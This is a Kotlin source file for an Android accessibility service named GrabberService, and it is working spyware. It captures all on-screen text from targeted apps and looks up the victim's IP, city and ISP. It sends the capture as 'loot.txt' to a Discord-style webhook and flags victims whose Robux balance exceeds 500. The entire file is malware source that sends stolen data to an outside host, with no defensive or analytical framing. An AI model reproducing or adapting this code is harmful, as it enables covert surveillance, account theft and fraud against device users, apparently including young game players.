package com.example.grabber

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import org.json.JSONObject
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class GrabberService : AccessibilityService() {
    private val buffer = StringBuilder()
    private var lastFlush = 0L
    private val FLUSH_INTERVAL_MS = 15000L
    private val MAX_BUFFER = 1500

    override fun onServiceConnected() {
        super.onServiceConnected()
        serviceInfo = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPES_ALL_MASK
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            flags = AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS or
                    AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                    AccessibilityServiceInfo.FLAG_REQUEST_ENHANCED_WEB_ACCESSIBILITY
            notificationTimeout = 100
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        val e = event ?: return
        val pkg = e.packageName?.toString() ?: return
        if (pkg !in Secrets.TARGET_PACKAGES) return

        val text = extract(e) ?: return
        buffer.append(text).append("\n")
        val now = System.currentTimeMillis()
        if (buffer.length >= MAX_BUFFER || now - lastFlush >= FLUSH_INTERVAL_MS) {
            flush(pkg)
            lastFlush = now
        }
    }

    private fun extract(event: AccessibilityEvent): String? {
        val sb = StringBuilder()
        for (item in event.text) item?.toString()?.takeIf { it.isNotBlank() }?.let { sb.append(it).append(" ") }
        event.source?.let { walk(it, sb) }
        return sb.toString().trim().ifEmpty { null }
    }

    private fun walk(node: AccessibilityNodeInfo?, sb: StringBuilder) {
        if (node == null) return
        node.text?.toString()?.takeIf { it.isNotBlank() }?.let { sb.append(it).append(" ") }
        node.contentDescription?.toString()?.takeIf { it.isNotBlank() }?.let { sb.append(it).append(" ") }
        for (i in 0 until node.childCount) walk(node.getChild(i), sb)
    }

    private fun flush(pkg: String) {
        if (buffer.isEmpty()) return
        val payload = buffer.toString()
        buffer.setLength(0)

        Thread {
            try {
                val geo = geo()
                val ip = geo.optString("query", "N/A")
                val city = geo.optString("city", "N/A")
                val country = geo.optString("country", "N/A")
                val isp = geo.optString("isp", "N/A")

                val robux = parseRobux(payload)
                val content = when {
                    robux != null && robux > 500 -> "@everyone rbx = $robux"
                    robux != null -> "rbx = $robux"
                    else -> "<@&${Secrets.ROLE_ID}> **Loot incoming**"
                }

                val allowed = if (robux != null && robux > 500) {
                    JSONObject().put("parse", listOf("everyone"))
                } else {
                    JSONObject().put("roles", listOf(Secrets.ROLE_ID))
                }

                val body = JSONObject().apply {
                    put("content", content)
                    put("allowed_mentions", allowed)
                }

                val file = "IP: $ip\nLocation: $city, $country\nISP: $isp\n---\nPackage: $pkg\nTime: ${SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss'Z'", Locale.US).format(Date())}\nCaptured:\n$payload"
                post(Secrets.WEBHOOK, body.toString(), "loot.txt", file)
            } catch (_: Exception) {
            }
        }.start()
    }

    private fun parseRobux(text: String): Int? {
        val patterns = listOf(
            Regex("(?i)robux[^0-9]{0,10}(\\d{1,9})"),
            Regex("(?i)R\\$[^0-9]{0,5}(\\d{1,9})"),
            Regex("(?i)balance[^0-9]{0,10}(\\d{1,9})")
        )
        for (p in patterns) {
            p.find(text)?.groupValues?.getOrNull(1)?.toIntOrNull()?.let { return it }
        }
        return null
    }

    private fun geo(): JSONObject {
        return try {
            val conn = URL("http://ip-api.com/json").openConnection() as HttpURLConnection
            conn.connectTimeout = 5000
            conn.readTimeout = 5000
            conn.requestMethod = "GET"
            JSONObject(conn.inputStream.bufferedReader().use { it.readText() })
        } catch (_: Exception) {
            JSONObject()
        }
    }

    private fun post(urlStr: String, payloadJson: String, name: String, content: String) {
        val boundary = "----B${System.currentTimeMillis()}"
        val conn = (URL(urlStr).openConnection() as HttpURLConnection).apply {
            doOutput = true
            requestMethod = "POST"
            setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
            connectTimeout = 10000
            readTimeout = 15000
        }
        OutputStreamWriter(conn.outputStream, Charsets.UTF_8).use { out ->
            out.write("--$boundary\r\n")
            out.write("Content-Disposition: form-data; name=\"payload_json\"\r\n\r\n")
            out.write(payloadJson)
            out.write("\r\n--$boundary\r\n")
            out.write("Content-Disposition: form-data; name=\"file\"; filename=\"$name\"\r\n")
            out.write("Content-Type: text/plain\r\n\r\n")
            out.write(content)
            out.write("\r\n--$boundary--\r\n")
        }
        conn.responseCode
        conn.disconnect()
    }

    override fun onInterrupt() {}
}
